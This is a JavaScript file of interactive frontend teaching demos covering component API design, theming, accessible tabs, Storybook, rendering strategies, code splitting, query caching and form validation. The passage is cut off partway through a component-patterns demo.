/* Playgrounds: Design System Studio + Architecture path. */
(function () {
  "use strict";
  const { h, slider, seg, loop, reduce, wait, esc } = window.Q;
  const D = window.DEMOS;
  const code = (txt) => { const p = h("pre", { class: "codeout" }); p.textContent = txt; return p; };
  const btn = (label, on, primary) => h("button", { class: "btn sm" + (primary ? " primary" : ""), type: "button", onclick: on }, label);
  const chk = (id, label, on, checked) => { const c = h("input", { type: "checkbox", id }); if (checked) c.checked = true; c.onchange = () => on(c.checked); return h("label", { for: id, style: "display:flex;gap:6px;align-items:center;font-weight:700;font-size:.88rem" }, c, label); };
  const card = "border:2px solid var(--border);border-radius:16px;background:var(--card);padding:14px";
  const pill = (txt, bg) => h("span", { style: `padding:3px 10px;border-radius:99px;border:1.5px solid var(--border);background:${bg};font-weight:700;font-size:.78rem;color:var(--on-accent)` }, txt);
  const sample = (style, label) => h("span", { style: "display:inline-block;padding:9px 18px;border-radius:99px;border:2px solid var(--border);font-weight:800;" + style }, label);

  /* ---------- Component API design ---------- */
  D.apidesign = (el) => {
    let mode = "soup";
    const bools = { primary: true, secondary: false, outline: false, large: false, small: false };
    const v = { variant: "primary", size: "md" };
    const ctl = h("div", { class: "controls" }), out = h("div", { style: card + ";display:grid;gap:10px;justify-items:start" }), cd = code("");
    const render = () => {
      ctl.innerHTML = ""; out.innerHTML = "";
      ctl.append(seg([["soup", "Boolean soup"], ["variant", "Variant props"]], mode, (m) => { mode = m; render(); }));
      if (mode === "soup") {
        Object.keys(bools).forEach((k) => ctl.append(chk("ap" + k, k, (on) => { bools[k] = on; render(); }, bools[k])));
        const conflicts = [];
        if (bools.primary && bools.secondary) conflicts.push("primary and secondary at once");
        if (bools.large && bools.small) conflicts.push("large and small at once");
        if (bools.outline && bools.primary) conflicts.push("primary and outline: which wins?");
        const bg = bools.primary ? "var(--brand)" : bools.secondary ? "var(--card-2)" : "var(--card)";
        const pad = bools.large && bools.small ? "6px 30px" : bools.large ? "14px 26px" : bools.small ? "4px 10px" : "9px 18px";
        out.append(sample(`background:${bg};padding:${pad};${bools.outline ? "background:transparent;" : ""}`, "Buy now"));
        out.append(h("div", { style: `font-weight:700;color:${conflicts.length ? "var(--bad)" : "var(--good)"}` }, conflicts.length ? "⚠ Impossible state: " + conflicts.join("; ") : "Valid this time, but nothing stops a wrong combination."));
        out.append(h("span", { class: "muted", style: "font-size:.85rem" }, "5 booleans = 32 combinations, and only 6 of them make sense."));
        cd.textContent = `type ButtonProps = {\n  primary?: boolean; secondary?: boolean; outline?: boolean;\n  large?: boolean; small?: boolean;\n};\n\n<Button${Object.entries(bools).filter(([, x]) => x).map(([k]) => " " + k).join("")}>Buy now</Button>`;
      } else {
        const sel = (k, opts) => { const id = "apv" + k; const s = h("select", { id }, ...opts.map((o) => h("option", { value: o }, o))); s.value = v[k]; s.onchange = () => { v[k] = s.value; render(); }; return h("label", { class: "ctl", for: id }, k, s); };
        ctl.append(sel("variant", ["primary", "secondary", "ghost"]), sel("size", ["sm", "md", "lg"]));
        const bg = { primary: "var(--brand)", secondary: "var(--card-2)", ghost: "transparent" }[v.variant];
        const pad = { sm: "4px 10px", md: "9px 18px", lg: "14px 26px" }[v.size];
        out.append(sample(`background:${bg};padding:${pad};${v.variant === "ghost" ? "border-color:transparent;" : ""}`, "Buy now"));
        out.append(h("div", { style: "font-weight:700;color:var(--good)" }, "✓ 3 variants × 3 sizes = 9 combinations, all valid. Wrong values fail in the editor."));
        cd.textContent = `type ButtonProps = {\n  variant?: "primary" | "secondary" | "ghost";\n  size?: "sm" | "md" | "lg";\n  children: React.ReactNode;\n};\n\n<Button variant="${v.variant}" size="${v.size}">Buy now</Button>`;
      }
    };
    el.append(ctl, out, cd); render();
  };

  /* ---------- Theming in code ---------- */
  D.themecode = (el) => {
    const T = {
      light: { bg: "#FFFFFF", text: "#1E2A22", muted: "#5C6B62", action: "#2F8457", onAction: "#FFFFFF", border: "#D5DED8" },
      dark: { bg: "#151C18", text: "#EEF3EF", muted: "#A9B7AE", action: "#7FD6A2", onAction: "#0F1712", border: "#34443A" },
      contrast: { bg: "#000000", text: "#FFFFFF", muted: "#FFFFFF", action: "#FFE14D", onAction: "#000000", border: "#FFFFFF" },
      brand: { bg: "#FFF7F2", text: "#3A1F14", muted: "#7A5646", action: "#E0573A", onAction: "#FFFFFF", border: "#F0D5C7" }
    };
    let t = "light";
    const prev = h("div", { style: "border-radius:16px;padding:18px;display:grid;gap:10px;border:2px solid var(--border);transition:background .3s" });
    const css = code(""), comp = code(".button {\n  background: var(--color-action);\n  color: var(--color-on-action);\n  border-radius: var(--radius-md);\n}\n.card {\n  background: var(--color-bg);\n  color: var(--color-text);\n  border: 1px solid var(--color-border);\n}\n/* ↑ never changes between themes */");
    const render = () => {
      const v = T[t];
      Object.entries({ "--x-bg": v.bg, "--x-text": v.text, "--x-muted": v.muted, "--x-action": v.action, "--x-on": v.onAction, "--x-border": v.border }).forEach(([k, val]) => prev.style.setProperty(k, val));
      prev.style.background = v.bg;
      prev.innerHTML = `<b style="color:var(--x-text);font:700 1.1rem var(--f-display)">Your plants</b><span style="color:var(--x-muted);font-size:.9rem">3 need water today</span><div style="border:1px solid var(--x-border);border-radius:12px;padding:12px;color:var(--x-text)">Monstera · water in 2 days</div><span style="justify-self:start;padding:9px 18px;border-radius:12px;background:var(--x-action);color:var(--x-on);font-weight:800">Water now</span>`;
      css.textContent = `[data-theme="${t}"] {\n${Object.entries({ "color-bg": v.bg, "color-text": v.text, "color-muted": v.muted, "color-action": v.action, "color-on-action": v.onAction, "color-border": v.border }).map(([k, x]) => `  --${k}: ${x};`).join("\n")}\n}`;
    };
    el.append(h("div", { class: "controls" }, seg([["light", "Light"], ["dark", "Dark"], ["contrast", "High contrast"], ["brand", "Brand B"]], t, (v) => { t = v; render(); })), h("div", { class: "row2", style: "align-items:start" }, prev, h("div", null, h("p", { class: "eyebrow" }, "Theme tokens (change)"), css, h("p", { class: "eyebrow", style: "margin-top:10px" }, "Component CSS (stays the same)"), comp)));
    render();
  };

  /* ---------- Accessible tabs ---------- */
  D.a11ytabs = (el) => {
    let mode = "good";
    const tabs = [["care", "Care", "Water weekly, bright indirect light."], ["pests", "Pests", "Check leaves for spider mites monthly."], ["repot", "Repotting", "Repot every 2 years in spring."]];
    const host = h("div", { style: card });
    const log = h("ol", { style: "margin:0;padding-left:20px;font-size:.88rem;display:grid;gap:4px;max-height:160px;overflow:auto" });
    const say = (t) => { log.append(h("li", null, t)); log.scrollTop = log.scrollHeight; };
    const render = () => {
      host.innerHTML = ""; log.innerHTML = "";
      let cur = 0;
      if (mode === "good") {
        const list = h("div", { role: "tablist", "aria-label": "Plant guide", style: "display:flex;gap:6px;border-bottom:2px solid var(--border);padding-bottom:6px" });
        const panel = h("div", { role: "tabpanel", tabindex: "0", style: "padding:12px 4px" });
        const btns = tabs.map(([id, label], i) => { const b = h("button", { role: "tab", id: "tb-" + id, type: "button", "aria-selected": String(i === 0), tabindex: i === 0 ? "0" : "-1", style: "padding:8px 14px;border-radius:10px;border:2px solid var(--border);font:inherit;font-weight:700;cursor:pointer" }, label); return b; });
        const select = (i, focus) => { cur = i; btns.forEach((b, k) => { b.setAttribute("aria-selected", String(k === i)); b.tabIndex = k === i ? 0 : -1; b.style.background = k === i ? "var(--brand)" : "var(--card)"; }); panel.textContent = tabs[i][2]; panel.setAttribute("aria-labelledby", "tb-" + tabs[i][0]); if (focus) btns[i].focus(); };
        btns.forEach((b, i) => { b.onclick = () => select(i, true); b.onfocus = () => say(`“${tabs[i][1]}, tab, ${b.getAttribute("aria-selected") === "true" ? "selected, " : ""}${i + 1} of ${tabs.length}”`); b.onkeydown = (e) => { if (e.key === "ArrowRight" || e.key === "ArrowLeft") { e.preventDefault(); select((cur + (e.key === "ArrowRight" ? 1 : tabs.length - 1)) % tabs.length, true); } if (e.key === "Home") { e.preventDefault(); select(0, true); } if (e.key === "End") { e.preventDefault(); select(tabs.length - 1, true); } }; list.append(b); });
        panel.onfocus = () => say("“Care, tab panel” → reads the content");
        host.append(list, panel); select(0, false);
      } else {
        const list = h("div", { style: "display:flex;gap:6px;border-bottom:2px solid var(--border);padding-bottom:6px" });
        const panel = h("div", { style: "padding:12px 4px" });
        tabs.forEach(([id, label, txt], i) => { const d = h("div", { style: `padding:8px 14px;border-radius:10px;border:2px solid var(--border);font-weight:700;cursor:pointer;background:${i === 0 ? "var(--brand)" : "var(--card)"}` }, label); d.onclick = () => { [...list.children].forEach((x, k) => (x.style.background = k === i ? "var(--brand)" : "var(--card)")); panel.textContent = txt; say(`Clicked “${label}” with the mouse. Keyboard users can't reach it at all.`); }; list.append(d); });
        panel.textContent = tabs[0][2];
        host.append(list, panel);
        say("Try pressing Tab: focus skips the tabs entirely. A screen reader hears plain text, not tabs.");
      }
    };
    el.append(h("div", { class: "controls" }, seg([["good", "Accessible (ARIA tabs)"], ["bad", "Broken (clickable divs)"]], mode, (m) => { mode = m; render(); })), h("div", { class: "caption" }, "Click the first tab, then use ← → , Home and End. The log shows what a screen reader would say."), h("div", { class: "row2", style: "align-items:start" }, host, h("div", { class: "lane", style: "min-height:0" }, h("h4", null, "Screen reader & keyboard log"), log)),
      code('<div role="tablist" aria-label="Plant guide">\n  <button role="tab" aria-selected="true" aria-controls="p1" tabindex="0">Care</button>\n  <button role="tab" aria-selected="false" aria-controls="p2" tabindex="-1">Pests</button>\n</div>\n<div role="tabpanel" id="p1" tabindex="0">…</div>'));
    render();
  };

  /* ---------- Storybook ---------- */
  D.storybook = (el) => {
    const stories = { Primary: { label: "Water now", variant: "primary", size: "md", disabled: false, loading: false }, Secondary: { label: "Later", variant: "secondary", size: "md", disabled: false, loading: false }, Disabled: { label: "Water now", variant: "primary", size: "md", disabled: true, loading: false }, Loading: { label: "Saving", variant: "primary", size: "md", disabled: false, loading: true }, LongLabel: { label: "Water every plant in the living room now", variant: "primary", size: "sm", disabled: false, loading: false } };
    let cur = "Primary", args = Object.assign({}, stories.Primary);
    const side = h("nav", { "aria-label": "Stories", style: "display:grid;gap:4px;align-content:start;border-right:2px solid var(--border);padding-right:10px;min-width:0" });
    const canvas = h("div", { style: "display:grid;place-items:center;min-height:150px;border:2px dashed var(--ink-3);border-radius:12px;background:var(--card-2);padding:16px" });
    const ctrls = h("div", { style: "display:grid;gap:8px" });
    const cd = code("");
    const render = () => {
      side.innerHTML = '<span class="eyebrow">Components / Button</span>';
      Object.keys(stories).forEach((k) => { const b = h("button", { type: "button", style: `text-align:left;padding:6px 10px;border-radius:8px;border:0;font:inherit;font-weight:700;cursor:pointer;background:${k === cur ? "var(--brand)" : "transparent"};color:var(--ink)` }, k); b.onclick = () => { cur = k; args = Object.assign({}, stories[k]); render(); }; side.append(b); });
      const pad = { sm: "6px 12px", md: "10px 18px", lg: "14px 24px" }[args.size];
      canvas.innerHTML = ""; canvas.append(sample(`padding:${pad};max-width:240px;text-align:center;background:${args.variant === "primary" ? "var(--brand)" : "var(--card)"};${args.disabled ? "opacity:.45;" : ""}`, (args.loading ? "⏳ " : "") + args.label));
      ctrls.innerHTML = "";
      const lab = h("input", { type: "text", id: "sbLabel", value: args.label, style: "width:100%;box-sizing:border-box;font:inherit;padding:6px 8px;border:2px solid var(--border);border-radius:8px;background:var(--card);color:var(--ink)" }); lab.oninput = () => { args.label = lab.value; draw(); };
      const vs = h("select", { id: "sbVar" }, h("option", null, "primary"), h("option", null, "secondary")); vs.value = args.variant; vs.onchange = () => { args.variant = vs.value; render(); };
      ctrls.append(h("label", { class: "ctl", for: "sbLabel" }, "label", lab), h("label", { class: "ctl", for: "sbVar" }, "variant", vs), seg([["sm", "sm"], ["md", "md"], ["lg", "lg"]], args.size, (s) => { args.size = s; render(); }), chk("sbDis", "disabled", (x) => { args.disabled = x; render(); }, args.disabled), chk("sbLoad", "loading", (x) => { args.loading = x; render(); }, args.loading));
      draw();
    };
    const draw = () => {
      const pad = { sm: "6px 12px", md: "10px 18px", lg: "14px 24px" }[args.size];
      canvas.innerHTML = ""; canvas.append(sample(`padding:${pad};max-width:240px;text-align:center;background:${args.variant === "primary" ? "var(--brand)" : "var(--card)"};${args.disabled ? "opacity:.45;" : ""}`, (args.loading ? "⏳ " : "") + args.label));
      cd.textContent = `// Button.stories.tsx\nexport default { component: Button };\n\nexport const ${cur} = {\n  args: ${JSON.stringify(args, null, 2).replace(/\n/g, "\n  ")},\n};`;
    };
    el.append(h("div", { style: "display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,180px),1fr));gap:14px;align-items:start" }, side, canvas, h("div", null, h("p", { class: "eyebrow" }, "Controls"), ctrls)), cd);
    render();
  };

  /* ---------- Token pipeline + semver ---------- */
  D.semver = (el) => {
    const stages = [["Figma variable", "color/action/primary = #2F8457  (mode: Light)"], ["tokens.json", '{ "color": { "action": { "primary": { "$value": "#2F8457", "$type": "color" } } } }'], ["Style Dictionary build", "npx style-dictionary build  →  css/, ts/, ios/, android/"], ["Outputs", ":root { --color-action-primary: #2F8457; }\nexport const colorActionPrimary = \"#2F8457\";"]];
    let st = 0, ver = [2, 4, 1];
    const pipe = h("div", { style: "display:flex;flex-wrap:wrap;gap:6px;align-items:center" });
    const detail = code("");
    const vEl = h("b", { class: "tabnum", style: "font:800 2rem var(--f-display)" });
    const log = h("ul", { style: "margin:0;padding-left:18px;display:grid;gap:4px;font-size:.88rem" });
    const paint = () => {
      pipe.innerHTML = "";
      stages.forEach(([n], i) => { const b = h("button", { type: "button", style: `padding:8px 12px;border-radius:12px;border:2px solid var(--border);font:inherit;font-weight:700;cursor:pointer;background:${i === st ? "var(--c-lime)" : i < st ? "color-mix(in srgb, var(--c-lime) 30%, var(--card))" : "var(--card)"};color:var(--ink)` }, n); b.onclick = () => { st = i; paint(); }; pipe.append(b); if (i < stages.length - 1) pipe.append(h("span", { "aria-hidden": "true" }, "→")); });
      detail.textContent = stages[st][1];
      vEl.textContent = "v" + ver.join(".");
    };
    const change = (label, kind) => btn(label, () => {
      if (kind === "major") ver = [ver[0] + 1, 0, 0]; else if (kind === "minor") ver = [ver[0], ver[1] + 1, 0]; else ver = [ver[0], ver[1], ver[2] + 1];
      log.prepend(h("li", null, h("b", null, `v${ver.join(".")} (${kind}): `), label + (kind === "major" ? " — includes migration notes" : "")));
      paint();
    });
    el.append(h("p", { class: "eyebrow" }, "From Figma to code (click a stage)"), pipe, detail,
      h("div", { class: "row2", style: "align-items:start;margin-top:14px" }, h("div", { style: card + ";display:grid;gap:8px" }, h("span", { class: "eyebrow" }, "Your package version"), vEl, h("div", { style: "display:flex;flex-wrap:wrap;gap:6px" }, change("Fix focus ring bug", "patch"), change("Add ghost variant", "minor"), change("Add color.info token", "minor"), change("Rename prop type → variant", "major"), change("Remove Badge component", "major"), btn("Reset", () => { ver = [2, 4, 1]; log.innerHTML = ""; paint(); }))),
        h("div", { class: "lane", style: "min-height:0" }, h("h4", null, "CHANGELOG.md"), log)));
    paint();
  };

  /* ---------- Rendering strategies ---------- */
  D.render = (el) => {
    const P = {
      csr: { name: "Client-side (CSR)", bars: [["HTML (empty shell)", 0, 120, "var(--c-sky)"], ["Download JavaScript", 120, 820, "var(--c-violet)"], ["Fetch data in browser", 820, 1250, "var(--c-sun)"], ["Render in browser", 1250, 1400, "var(--c-coral)"]], content: 1400, inter: 1400 },
      ssr: { name: "Server-side (SSR)", bars: [["Server fetches & renders", 0, 320, "var(--c-leaf)"], ["HTML with content", 320, 480, "var(--c-sky)"], ["Download JavaScript", 480, 980, "var(--c-violet)"], ["Hydrate", 980, 1100, "var(--c-coral)"]], content: 480, inter: 1100 },
      ssg: { name: "Static (SSG)", bars: [["Prebuilt HTML from CDN", 0, 90, "var(--c-sky)"], ["Download JavaScript", 90, 590, "var(--c-violet)"], ["Hydrate", 590, 700, "var(--c-coral)"]], content: 90, inter: 700 }
    };
    let k = "csr", stop = null;
    const MAX = 1500;
    const chart = h("div", { style: "display:grid;gap:6px" });
    const page = h("div", { style: card + ";min-height:150px;display:grid;gap:8px;align-content:start" });
    const stats = h("div", { class: "statgrid" });
    const run = () => {
      if (stop) stop();
      const p = P[k];
      chart.innerHTML = "";
      const fills = p.bars.map(([n, a, b, c]) => { const f = h("i", { style: `position:absolute;top:0;bottom:0;left:${(a / MAX) * 100}%;width:0;background:${c};border-radius:6px;border:1.5px solid var(--border)` }); chart.append(h("div", { style: "display:grid;grid-template-columns:170px 1fr;gap:8px;align-items:center;font-size:.82rem" }, h("span", null, n), h("div", { style: "position:relative;height:18px" }, f))); return [f, a, b]; });
      stats.innerHTML = `<div class="stat"><b>${p.content} ms</b><span>content visible</span></div><div class="stat"><b>${p.inter} ms</b><span>interactive</span></div>`;
      let t = 0;
      stop = loop((dt) => {
        t += dt * (reduce() ? 20 : 0.9);
        fills.forEach(([f, a, b]) => (f.style.width = (Math.max(0, Math.min(t, b) - a) / MAX) * 100 + "%"));
        const vis = t >= p.content, inter = t >= p.inter;
        page.innerHTML = vis ? `<b style="font:700 1.1rem var(--f-display)">Monstera Deliciosa</b><span class="muted">Large pot · $34</span><span style="justify-self:start;padding:8px 16px;border-radius:99px;border:2px solid var(--border);font-weight:800;background:${inter ? "var(--brand)" : "var(--card-2)"}">${inter ? "Add to cart" : "Add to cart (not ready…)"}</span>` : '<span class="muted">⏳ blank page…</span>';
        if (t >= MAX) { stop(); stop = null; }
      });
    };
    el.append(h("div", { class: "controls" }, seg(Object.keys(P).map((x) => [x, P[x].name]), k, (v) => { k = v; run(); }), btn("▶ Replay", run, true)), h("div", { class: "row2", style: "align-items:start" }, chart, page), stats,
      h("div", { class: "caption" }, "Timings are illustrative. In SSR and SSG the content shows early, but the button only works after hydration."));
    run();
    return () => stop && stop();
  };

  /* ---------- Server components ---------- */
  D.rsc = (el) => {
    const N = [["Page", 0, 4, false, "layout"], ["Header", 1, 6, false, ""], ["ProductInfo", 1, 8, true, "reads the database"], ["ImageCarousel", 1, 38, false, "swipe + state"], ["Reviews", 1, 12, true, "reads the database"], ["LikeButton", 2, 3, false, "useState + onClick"], ["Footer", 1, 3, false, ""]];
    const parent = { Header: "Page", ProductInfo: "Page", ImageCarousel: "Page", Reviews: "Page", LikeButton: "Reviews", Footer: "Page" };
    const needs = { ImageCarousel: true, LikeButton: true };
    const client = { ImageCarousel: true, LikeButton: true };
    const tree = h("div", { style: "display:grid;gap:6px" });
    const stats = h("div", { class: "statgrid" });
    const isClient = (n) => { let x = n; while (x) { if (client[x]) return true; x = parent[x]; } return false; };
    const render = () => {
      tree.innerHTML = ""; let kb = 42; const warns = [];
      N.forEach(([n, depth, size, data, note]) => {
        const c = isClient(n);
        if (c) kb += size;
        if (c && data) warns.push(`${n} reads the database but is now a client component: it needs an API route instead.`);
        if (!c && needs[n]) warns.push(`${n} uses state/events but is a server component: it would crash.`);
        const box = h("input", { type: "checkbox", id: "rsc" + n }); box.checked = !!client[n]; box.onchange = () => { client[n] = box.checked; render(); };
        tree.append(h("div", { style: `margin-left:${depth * 26}px;display:flex;flex-wrap:wrap;align-items:center;gap:8px;padding:8px 10px;border:2px solid var(--border);border-radius:12px;background:${c ? "color-mix(in srgb, var(--c-pink) 22%, var(--card))" : "color-mix(in srgb, var(--c-leaf) 18%, var(--card))"}` },
          h("b", { style: "font-family:var(--f-mono);font-size:.85rem" }, "<" + n + ">"), pill(c ? "client" : "server", c ? "var(--c-pink)" : "var(--c-leaf)"), note ? h("span", { class: "muted", style: "font-size:.8rem" }, note) : null,
          h("label", { for: "rsc" + n, style: "margin-left:auto;display:flex;gap:6px;align-items:center;font:600 .8rem var(--f-mono)" }, box, '"use client"')));
      });
      stats.innerHTML = `<div class="stat"><b>${kb} KB</b><span>JavaScript sent to the browser (example sizes)</span></div><div class="stat"><b>${warns.length ? "⚠ " + warns.length : "✓"}</b><span>${warns.length ? "problems" : "boundary looks right"}</span></div>`;
      wl.innerHTML = ""; warns.forEach((w) => wl.append(h("li", null, w)));
    };
    const wl = h("ul", { style: "margin:8px 0 0;padding-left:18px;color:var(--bad);font-size:.88rem;display:grid;gap:4px" });
    el.append(h("div", { class: "caption" }, "Try ticking \"use client\" on Page: everything under it becomes client code. Then untick it and keep it only on the interactive leaves."), tree, stats, wl);
    render();
  };

  /* ---------- Code splitting ---------- */
  D.bundles = (el) => {
    const F = [["React + app core", 80, false, "Every page"], ["Home page", 40, false, "/"], ["Charts library", 400, true, "/reports"], ["Rich-text editor", 250, true, "/notes"], ["Map widget", 300, true, "/stores"], ["Settings", 60, true, "/settings"]];
    const lazy = {};
    const bars = h("div", { style: "display:grid;gap:6px" });
    const stats = h("div", { class: "statgrid" });
    const render = () => {
      bars.innerHTML = ""; let init = 0; const total = F.reduce((a, f) => a + f[1], 0);
      F.forEach(([n, kb, canLazy, route], i) => {
        const isLazy = canLazy && lazy[i]; if (!isLazy) init += kb;
        const c = h("input", { type: "checkbox", id: "bz" + i, disabled: canLazy ? null : "" }); c.checked = !!isLazy; c.onchange = () => { lazy[i] = c.checked; render(); };
        bars.append(h("div", { style: "display:grid;grid-template-columns:minmax(150px,200px) 1fr auto;gap:10px;align-items:center;font-size:.85rem" },
          h("label", { for: "bz" + i, style: "display:flex;gap:6px;align-items:center;font-weight:700" }, c, n), h("div", { style: "height:16px;border:1.5px solid var(--border);border-radius:6px;overflow:hidden;background:var(--card-2)" }, h("i", { style: `display:block;height:100%;width:${(kb / 400) * 100}%;background:${isLazy ? "var(--ink-3)" : "var(--c-orange)"};transition:background .3s` })), h("span", { class: "tabnum muted" }, `${kb} KB · ${isLazy ? "loads on " + route : "initial"}`)));
      });
      const secs = (init * 8) / 10000 + init / 1000;
      stats.innerHTML = `<div class="stat"><b>${init} KB</b><span>initial JavaScript (of ${total} KB)</span></div><div class="stat"><b>${secs.toFixed(1)} s</b><span>download + parse on 10 Mbps (rough)</span></div>`;
    };
    el.append(h("div", { class: "caption" }, "Tick a feature to lazy-load it: its code moves out of the initial bundle and loads only on its page."), bars, stats,
      code('const Reports = lazy(() => import("./features/reports/Reports"));\n\n<Suspense fallback={<Spinner />}>\n  <Reports />\n</Suspense>'));
    render();
  };

  /* ---------- Kinds of state ---------- */
  D.statesort = (el) => {
    const K = [["local", "Local UI"], ["form", "Form"], ["url", "URL"], ["global", "Global client"], ["server", "Server"]];
    const items = [["Is the dropdown open?", "local", "Only this component cares."], ["Search query and filters on a shop page", "url", "Shareable and survives reloads."], ["The list of products from the API", "server", "Lives in the database; cache it with a server-state library."], ["Light or dark theme choice", "global", "Many components need it, and it isn't from the server."], ["What the user typed into the sign-up form", "form", "Belongs to the form until it's submitted."], ["Current tab on a settings page", "url", "Linking to a tab should work."], ["The logged-in user's profile", "server", "It comes from the server; cache it and refetch when it changes."], ["Is the image lightbox showing?", "local", "Short-lived UI state for one component."], ["Items in a shopping cart (saved to the account)", "server", "Persisted on the server; optimistic updates keep it snappy."], ["Which onboarding tip was dismissed this session", "global", "Shared across screens, client-only."]];
    let score = 0, answered = 0;
    const list = h("div", { style: "display:grid;gap:8px" });
    const sc = h("b", { class: "tabnum" });
    items.forEach(([q, ans, why]) => {
      const fb = h("div", { style: "font-size:.85rem" });
      const row = h("div", { style: card + ";display:grid;gap:6px;padding:10px 12px" }, h("b", null, q));
      const opts = h("div", { style: "display:flex;flex-wrap:wrap;gap:6px" });
      let done = false;
      K.forEach(([k, label]) => { const b = h("button", { type: "button", style: "padding:5px 12px;border-radius:99px;border:2px solid var(--border);background:var(--card);font:inherit;font-weight:700;font-size:.82rem;cursor:pointer;color:var(--ink)" }, label); b.onclick = () => { if (done) return; const ok = k === ans; if (ok) { done = true; answered++; score++; b.style.background = "var(--good)"; b.style.color = "#fff"; fb.innerHTML = `<b style="color:var(--good)">✓ ${label}.</b> ${esc(why)}`; } else { b.style.background = "color-mix(in srgb, var(--bad) 20%, var(--card))"; fb.innerHTML = `<b style="color:var(--bad)">Not quite.</b> Try another home.`; score = Math.max(0, score - 0); } sc.textContent = `${score} / ${items.length} sorted`; }; opts.append(b); });
      row.append(opts, fb); list.append(row);
    });
    sc.textContent = `0 / ${items.length} sorted`;
    el.append(h("div", { class: "controls" }, h("span", { class: "eyebrow" }, "Where does each piece of state live?"), sc), list);
  };

  /* ---------- Server state cache ---------- */
  D.querycache = (el) => {
    let useCache = true, stale = 10;
    const cache = {};
    const view = h("div", { style: card + ";min-height:120px;display:grid;gap:8px;align-content:start" });
    const net = h("ol", { style: "margin:0;padding-left:20px;font:.8rem/1.6 var(--f-mono);max-height:180px;overflow:auto" });
    const go = async (page) => {
      const now = Date.now(), c = cache[page], age = c ? (now - c.t) / 1000 : Infinity;
      const show = (data, note) => { view.innerHTML = ""; view.append(h("b", { style: "font:700 1.1rem var(--f-display)" }, page === "products" ? "Products" : "Monstera details"), h("span", null, data), note ? h("span", { style: "font-size:.8rem;font-weight:700;color:var(--warn)" }, note) : null); };
      const fetchIt = async (bg) => { net.append(h("li", null, `GET /api/${page} ${bg ? "(background refresh)" : ""}`)); net.scrollTop = net.scrollHeight; await wait(reduce() ? 50 : 900); cache[page] = { t: Date.now(), d: page === "products" ? "Monstera · Fern · Cactus (prices updated " + new Date().toLocaleTimeString() + ")" : "Water weekly · bright light · $34" }; };
      if (useCache && c && age < stale) { show(c.d, "✓ fresh from cache, no request"); return; }
      if (useCache && c) { show(c.d, "↻ showing cache, refreshing in background…"); await fetchIt(true); show(cache[page].d, ""); return; }
      view.innerHTML = '<span class="muted">⏳ Loading…</span>'; await fetchIt(false); show(cache[page].d, "");
    };
    el.append(h("div", { class: "controls" }, chk("qcOn", "Use a query cache", (v) => { useCache = v; Object.keys(cache).forEach((k) => delete cache[k]); }, true), slider("staleTime (s)", 0, 30, stale, 1, (v) => (stale = v)), btn("Products", () => go("products"), true), btn("Details", () => go("details"))),
      h("div", { class: "row2", style: "align-items:start" }, view, h("div", { class: "lane", style: "min-height:0" }, h("h4", null, "Network"), net)),
      h("div", { class: "caption" }, "Click Products, then Details, then Products again. With the cache, returning is instant. After staleTime it still shows instantly and refreshes quietly."),
      code('const { data, isLoading } = useQuery({\n  queryKey: ["products"],\n  queryFn: api.getProducts,\n  staleTime: 10_000,\n});'));
  };

  /* ---------- Forms & validation ---------- */
  D.formval = (el) => {
    let timing = "blur";
    const rules = { email: (v) => (!v ? "Enter your email" : !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v) ? "Use an email like mai@example.com" : ""), password: (v) => (v.length < 8 ? "Use at least 8 characters" : !/\d/.test(v) ? "Add at least one number" : "") };
    const form = h("form", { style: card + ";display:grid;gap:10px;max-width:420px", novalidate: "" });
    const msg = h("div", { class: "caption" });
    const build = () => {
      form.innerHTML = ""; const touched = {}, errs = {};
      const fields = ["email", "password"].map((n) => {
        const id = "fv" + n, inp = h("input", { id, type: n === "password" ? "password" : "email", autocomplete: "off", style: "font:inherit;padding:9px 12px;border:2px solid var(--border);border-radius:10px;background:var(--card);color:var(--ink)" }), er = h("span", { style: "color:var(--bad);font-size:.85rem;font-weight:700;min-height:1.2em" });
        const check = () => { errs[n] = rules[n](inp.value); er.textContent = errs[n] ? "⚠ " + errs[n] : ""; inp.style.borderColor = errs[n] ? "var(--bad)" : "var(--border)"; };
        inp.oninput = () => { if (timing === "change" || (timing === "blur" && touched[n] && errs[n] !== undefined)) check(); };
        inp.onblur = () => { if (timing === "blur") { touched[n] = true; check(); } };
        form.append(h("label", { for: id, style: "display:grid;gap:4px;font-weight:700" }, n === "email" ? "Email" : "Password", inp, er));
        return check;
      });
      const sub = h("button", { class: "btn primary sm", type: "submit", style: "justify-self:start" }, "Create account");
      form.append(sub);
      form.onsubmit = (e) => { e.preventDefault(); fields.forEach((c) => c()); msg.textContent = Object.values(errs).some(Boolean) ? "Fix the highlighted fields. (The server would check the same schema again.)" : "✓ Valid: the same schema runs again on the server before saving."; };
      msg.textContent = { change: "On every keystroke: errors appear while people are still typing.", blur: "On blur, then live once a field has an error: the friendly default.", submit: "Only on submit: no help until the very end." }[timing];
    };
    el.append(h("div", { class: "controls" }, seg([["change", "Validate on change"], ["blur", "On blur (recommended)"], ["submit", "Only on submit"]], timing, (v) => { timing = v; build(); })), form, msg,
      code('// shared/schemas.ts — used by the form AND the API route\nexport const SignUp = z.object({\n  email: z.string().email("Use an email like mai@example.com"),\n  password: z.string().min(8).regex(/\\d/, "Add at least one number"),\n});'));
    build();
  };

  /* ---------- Component patterns ---------- */
  D.patterns = (el) => {
    let mode = "drill";
    const nodes = ["App", "Layout", "Sidebar", "Menu", "Avatar"];
    const tree = h("div", { style: "display:grid;gap:6px" });
    const cd = code("");
    const render = () => {
      tree.innerHTML = "";
      nodes.forEach((n, i) => {
        const gets = mode === "drill" ? i >= 0 : mode === "compose" ? n === "App" || n === "Avatar" : n === "App" || n === "Avatar";
        const uses = n === "Avatar" || n === "App";
        tree.append(h("div", { style: `margin-left:${i * 24}px;display:flex;gap:8px;align-items:center;padding:8px 10px;border:2px solid var(--border);border-radius:12px;background:${gets && !uses ? "color-mix(in srgb, var(--bad) 16%, var(--card))" : uses ? "color-mix(in srgb, var(--c-leaf) 20%, var(--card))" : "var(--card)"}` },
          h("b", { style: "font-family:var(--f-mono);font-size:.85rem" }, "<" + n + ">"), gets ? pill(n === "App" ? (mode === "context" ? "provides user" : "has user") : uses ? "uses user" : "passes user along", gets && !uses ? "var(--c-coral)" : "var(--c-leaf)") : h("span", { class: "muted", style: "font-size:.8rem" }, "doesn't know about user")));
      });
      cd.textContent = {
        drill: "<Layout user={user}>  →  <Sidebar user={user}>  →  <Menu user={user}>  →  <Avatar user={user} />\n// 3 components pass a prop they never use",
